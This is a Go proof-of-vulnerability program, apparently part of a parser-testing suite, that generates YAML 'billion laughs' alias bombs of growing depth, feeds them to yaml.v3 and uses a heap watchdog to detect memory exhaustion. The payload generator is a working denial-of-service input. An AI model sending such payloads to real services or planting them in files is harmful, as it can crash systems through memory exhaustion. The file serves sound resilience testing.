// Command yamlv3-03-alias-bomb — The YAML alias bomb (billion laughs): anchor `aN` names `a(N-1)` twice, so expanding `root` costs `2^n` node visits from a document that grows linearly.
//
// Runs the shared go-ttt escalation harness: generate g(n), consume it, and print one line per level
// until the consumer dies or the watchdog fires. Every string the harness prints is fixed by the
// protocol run-all-povs-go.sh greps and build-analysis-summary.py regresses over.
//
//	go run .                  # escalate (what run-all-povs-go.sh does)
//	go run . -emit ../input   # regenerate the committed payloads
package main

import (
	"flag"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"time"

	"gopkg.in/yaml.v3"

	"github.com/ssc-fort/go-ttt/escalate"
)

var (
	capGB      = flag.Float64("cap", 4, "abort the run if live heap exceeds this many GB (0 = no watchdog)")
	escalateOn = flag.Bool("escalate", false, "accepted for runner parity; escalation is the default mode")
	emitDir    = flag.String("emit", "", "write g(1..10) to this directory instead of escalating")
)

func main() {
	flag.Parse()
	_ = *escalateOn
	if *emitDir != "" {
		if err := emit(*emitDir); err != nil {
			fmt.Fprintln(os.Stderr, "emit:", err)
			os.Exit(1)
		}
		return
	}
	// Go has no hard heap cap (GOMEMLIMIT is a GC target), so the PoV's own watchdog is the only
	// bound. run-all-povs-go.sh reports a watchdog abort as out-of-memory.
	if *capGB > 0 {
		go heapWatchdog(*capGB, escalate.Abort)
	}
	escalate.Run(escalate.Spec{Generate: generate, Consume: consume})
}

// generate builds g(level): the billion-laughs alias bomb: each anchor names its predecessor twice
func generate(level int) ([]byte, error) {
	n := max(2, level)
	var b strings.Builder
	b.WriteString("a0: &a0 [x]\n")
	for i := 1; i < n; i++ {
		fmt.Fprintf(&b, "a%d: &a%d [*a%d,*a%d]\n", i, i, i-1, i-1)
	}
	fmt.Fprintf(&b, "root: *a%d\n", n-1)
	return []byte(b.String()), nil
}

// consume runs the trigger: yaml.Unmarshal parses and decodes the document
func consume(data []byte) error {
	var v any
	return yaml.Unmarshal(data, &v)
}

// emit writes g(1..10) into dir, which is how input/ was produced.
func emit(dir string) error {
	for n := 1; n <= 10; n++ {
		b, err := generate(n)
		if err != nil {
			return err
		}
		if err := os.WriteFile(filepath.Join(dir, fmt.Sprintf("alias-bomb-%d.yaml", n)), b, 0o644); err != nil {
			return err
		}
	}
	return nil
}

// heapWatchdog reports through report once live heap crosses limitGB. What the parser accumulates
// stays reachable, so the GC reclaims none of it and crossing the cap is terminal.
func heapWatchdog(limitGB float64, report func(string)) {
	limit := uint64(limitGB * (1 << 30))
	for {
		var m runtime.MemStats
		runtime.ReadMemStats(&m)
		if m.HeapAlloc > limit {
			report(fmt.Sprintf("watchdog: live heap passed %.1f GB and is still growing -> would OOM", limitGB))
			return
		}
		time.Sleep(20 * time.Millisecond)
	}
}
